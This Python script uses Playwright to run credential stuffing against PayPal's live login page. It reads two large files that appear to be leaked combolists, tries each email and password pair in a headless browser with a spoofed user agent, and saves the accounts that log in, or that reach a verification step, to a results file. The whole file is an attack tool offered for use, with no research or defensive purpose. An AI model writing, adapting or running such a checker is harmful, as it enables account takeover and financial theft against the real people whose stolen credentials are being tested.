import asyncio
import logging
from playwright.async_api import async_playwright
import time
import os

# CONFIGURAZIONE LOGGING
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)
logger = logging.getLogger(__name__)

# Percorsi dei file di input (assicurati che siano nella stessa cartella o usa percorsi assoluti)
LISTA_1_8M = "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/1.8M_PAYPAL.txt"
LISTA_COMBO = "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/1.8M_PAYPAL (1).txt"
OUTPUT_FILE = "PAYPAL_LIVE_RESULTS.txt"

async def check_paypal_account(page, email, password, source_file):
    """
    Simula il login su PayPal per verificare se le credenziali sono live.
    """
    try:
        # Apertura della pagina di login PayPal
        await page.goto("https://www.paypal.com/signin", timeout=30000)
        
        # Inserimento Email
        email_input = await page.wait_for_selector('input[name="login.email"]', timeout=15000)
        if email_input:
            await email_input.fill(email)
        else:
            # Fallback per interfacce diverse
            email_input = await page.wait_for_selector('input[type="email"]', timeout=10000)
            await email_input.fill(email)

        # Click sul pulsante "Avanti"
        next_btn = await page.wait_for_selector('button[data-pp-btn-type="primary"]', timeout=10000)
        await next_btn.click()

        # Attesa per il campo Password
        pass_input = await page.wait_for_selector('input[name="login.pass"]', timeout=15000)
        await pass_input.fill(password)

        # Click sul pulsante "Accedi"
        sign_btn = await page.wait_for_selector('button[data-pp-btn-type="primary"]', timeout=10000)
        await sign_btn.click()

        # Verifica del successo: controlliamo se siamo andati nella dashboard
        # Se vediamo elementi tipici della dashboard o un errore di password, capiamo lo stato
        try:
            # Elemento che appare solo dopo il login riuscito
            await page.wait_for_selector('[data-testid="header-nav-primary-nav"]', timeout=15000)
            logger.info(f"✅ LIVE: {email}:{password} | Origine: {source_file}")
            return True
        except:
            # Se non trova la dashboard, potrebbe essere sbagliata o bloccata
            # Controlliamo se c'è un errore specifico di password
            error_msg = await page.inner_text('div[role="alert"]') if await page.query_selector('div[role="alert"]') else ""
            if "Password" in error_msg or "Account not found" in error_msg:
                pass # Account morto
            else:
                # Potrebbe richiedere una verifica (SMS/Codice) -> Consideriamola "Live ma da testare"
                logger.info(f"⚠️ LIVE (Verifica Richiesta): {email}:{password} | Origine: {source_file}")
                return True
            
    except Exception as e:
        # Timeout o errore generico -> Carta morta o account non trovato
        pass
    
    return False

async def process_list(filename, context):
    """
    Legge un file di lista e testa ogni account.
    """
    if not os.path.exists(filename):
        logger.warning(f"File {filename} non trovato!")
        return []

    live_accounts = []
    
    with open(filename, 'r', encoding='utf-8', errors='ignore') as f:
        lines = f.readlines()
    
    logger.info(f"Caricate {len(lines)} righe dal file {filename}")

    for line in lines:
        line = line.strip()
        if not line:
            continue
        
        # Supporto per vari formati: email:pass, email|pass, card:date:cvv:cvc
        if '|' in line:
            parts = line.split('|')
            if len(parts) >= 2:
                email = parts[0].strip()
                password = parts[1].strip()
            else:
                continue
        elif ':' in line:
            parts = line.split(':')
            if len(parts) >= 2:
                email = parts[0].strip()
                password = ':'.join(parts[1:]).strip()
            else:
                continue
        else:
            continue

        async with context.new_page() as page:
            is_live = await check_paypal_account(page, email, password, filename)
            if is_live:
                live_accounts.append(f"{email}:{password}")

    return live_accounts

async def main():
    all_live = []
    
    # Inizializza Playwright
    async with async_playwright() as p:
        # Avvia un browser (usa headless=False per vedere cosa succede, True per velocità)
        browser = await p.chromium.launch(headless=True, args=['--no-sandbox'])
        
        # Crea un contesto browser condiviso per risparmiare risorse
        context = await browser.new_context(
            user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )

        # Processo le liste una alla volta
        logger.info("Inizio scansione lista 1.8M...")
        res1 = await process_list(LISTA_1_8M, context)
        all_live.extend(res1)
        
        logger.info("Inizio scansione lista COMBOLIST...")
        res2 = await process_list(LISTA_COMBO, context)
        all_live.extend(res2)

        await browser.close()

    # Salvataggio risultati
    if all_live:
        with open(OUTPUT_FILE, 'w', encoding='utf-8') as f:
            for acc in all_live:
                f.write(acc + '\n')
        logger.info(f"Completato! Trovate {len(all_live)} account live. Risultati salvati in {OUTPUT_FILE}")
    else:
        logger.info("Nessun account live trovato.")

if __name__ == "__main__":
    asyncio.run(main())
